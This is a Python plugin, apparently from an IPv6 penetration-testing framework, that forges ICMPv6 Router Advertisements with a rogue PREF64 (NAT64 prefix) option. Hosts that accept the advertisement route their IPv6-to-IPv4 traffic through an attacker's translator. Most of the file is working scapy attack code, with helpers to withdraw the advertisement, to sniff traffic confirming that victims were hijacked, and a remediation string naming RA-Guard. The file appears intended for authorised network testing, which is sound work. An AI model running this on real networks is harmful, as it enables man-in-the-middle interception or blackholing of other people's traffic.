"""Rogue PREF64 advertisement - NAT64 prefix manipulation (survey 3.5).

Root cause: a host can learn the NAT64 translation prefix from an RA PREF64 option
(RFC 8781) as well as from DNS64. The option is unauthenticated like every other ND
message, so an attacker can advertise its own prefix and make clients synthesise IPv6
destinations that route to the attacker's translator - a man-in-the-middle for all
IPv6->IPv4 traffic, or a black hole. This is the on-link analogue of the DNS64
"synthesis-prefix manipulation" the survey lists as a DoS/eavesdropping lever.
"""
from __future__ import annotations

from collections.abc import Callable

from scapy.layers.inet6 import (
    ICMPv6ND_RA,
    ICMPv6NDOptPREF64,
    ICMPv6NDOptSrcLLAddr,
    IPv6,
)

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire

# RFC 8781 Prefix Length Code: maps NAT64 prefix length -> 3-bit code.
_PLC = {96: 0, 64: 1, 56: 2, 48: 3, 40: 4, 32: 5}
_PREF = {"low": 3, "medium": 0, "high": 1}


class RoguePref64(AttackPlugin):
    id = "nat64-pref64-rogue"
    name = "Rogue PREF64 (NAT64 prefix manipulation)"
    category = "nat64"
    aliases = ("pref64-rogue", "nat64-rogue")
    description = (
        "Advertise a rogue NAT64 prefix via the RA PREF64 option (RFC 8781) so clients "
        "route IPv6->IPv4 traffic through the attacker's translator (MITM / black hole)."
    )
    survey_ref = "3.5"
    rfc_refs = ("RFC 8781", "RFC 6146", "RFC 7050")
    severity = "high"
    dangerous = True
    requires_root = True
    undoable = True
    efficacy = (
        "Effective only against hosts that honour the RA PREF64 option (RFC 8781; e.g. "
        "modern Android/Linux) and where RA-Guard (RFC 6105) is absent; hosts that learn "
        "NAT64 only via DNS64 are unaffected."
    )

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("prefix", "rogue NAT64 prefix (pref/len; len in {96,64,56,48,40,32})",
                         default="2001:db8:64::/96"),
            PluginOption("lifetime", "router + PREF64 lifetime in seconds", default=1800, type=int),
            PluginOption("preference", "router preference", default="high",
                         choices=["low", "medium", "high"]),
            PluginOption("src", "override source link-local address", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        src_ip = ctx.opt("src") or ctx.src_ip
        prefix, _, plen = ctx.opt("prefix", "2001:db8:64::/96").partition("/")
        plen = int(plen or 96)
        plc = _PLC.get(plen, 0)
        life = int(ctx.opt("lifetime", 1800))
        scaled = min(life // 8, 0x1FFF)  # PREF64 lifetime is in units of 8 seconds (13 bits)
        rlife = min(life, 0xFFFF)        # RA Router Lifetime is a 16-bit field - clamp it too
        prf = _PREF.get(ctx.opt("preference", "high"), 1)

        eth = wire.ether_for(wire.ALL_NODES, src_mac)
        ip = IPv6(src=src_ip, dst=wire.ALL_NODES, hlim=255)
        ra = (ICMPv6ND_RA(routerlifetime=rlife, prf=prf, chlim=64)
              / ICMPv6NDOptPREF64(prefix=prefix, plc=plc, scaledlifetime=scaled)
              / ICMPv6NDOptSrcLLAddr(lladdr=src_mac))
        return [eth / ip / ra]

    def undo(self, ctx: AttackContext) -> Callable[[], None] | None:
        """Withdraw the rogue PREF64 (scaledlifetime=0) and router (routerlifetime=0)."""
        src_mac = ctx.src_mac
        src_ip = ctx.opt("src") or ctx.src_ip
        prefix, _, plen = ctx.opt("prefix", "2001:db8:64::/96").partition("/")
        plen = int(plen or 96)
        plc = _PLC.get(plen, 0)
        eth = wire.ether_for(wire.ALL_NODES, src_mac)
        withdraw = (eth / IPv6(src=src_ip, dst=wire.ALL_NODES, hlim=255)
                    / ICMPv6ND_RA(routerlifetime=0, prf=0)
                    / ICMPv6NDOptPREF64(prefix=prefix, plc=plc, scaledlifetime=0)
                    / ICMPv6NDOptSrcLLAddr(lladdr=src_mac))

        def _revert() -> None:
            wire.sendp_l2(withdraw, ctx.interface, verbose=ctx.verbose)

        return _revert

    # -------------------------------------------------- attacker-observable verification
    def verify_filter(self, ctx: AttackContext) -> str | None:
        prefix, _, plen = ctx.opt("prefix", "2001:db8:64::/96").partition("/")
        return f"ip6 dst net {prefix}/{plen or '96'}"

    def verify(self, ctx: AttackContext, observed: list) -> list[dict]:
        import ipaddress

        from scapy.layers.inet6 import IPv6

        prefix, _, plen = ctx.opt("prefix", "2001:db8:64::/96").partition("/")
        try:
            net = ipaddress.ip_network(f"{prefix}/{plen or 96}", strict=False)
        except Exception:
            net = None
        hits = []
        for pkt in observed:
            try:
                if net is not None and pkt.haslayer(IPv6):
                    dst = pkt[IPv6].dst
                    if ipaddress.ip_address(dst) in net:
                        hits.append((pkt[IPv6].src, dst))
            except Exception:
                continue
        if not hits:
            return []
        srcs = sorted({h[0] for h in hits})
        s = hits[0]
        return [{
            "type": "nat64-pref64-hijack",
            "title": "Host routed IPv6->IPv4 traffic through the attacker's NAT64 prefix",
            "severity": "high", "vantage": "observable",
            "rfc": "RFC 8781; RFC 6146",
            "detail": (
                f"{len(srcs)} host(s) ({', '.join(srcs)}) synthesised destinations in the "
                f"rogue NAT64 prefix {prefix}/{plen or 96} and sent traffic there, so their "
                "IPv6->IPv4 flows transit the attacker's translator (MITM)."
            ),
            "evidence": f"{len(hits)} packet(s) to the rogue PREF64; e.g. {s[0]} -> {s[1]}",
            "remediation": self.remediation(),
        }]

    def remediation(self) -> str:
        return (
            "Filter RAs with RA-Guard (RFC 6105) so only authorised routers advertise "
            "PREF64; validate the NAT64 prefix via RFC 7050 against trusted DNS64; prefer "
            "DNSSEC-validated discovery where possible."
        )
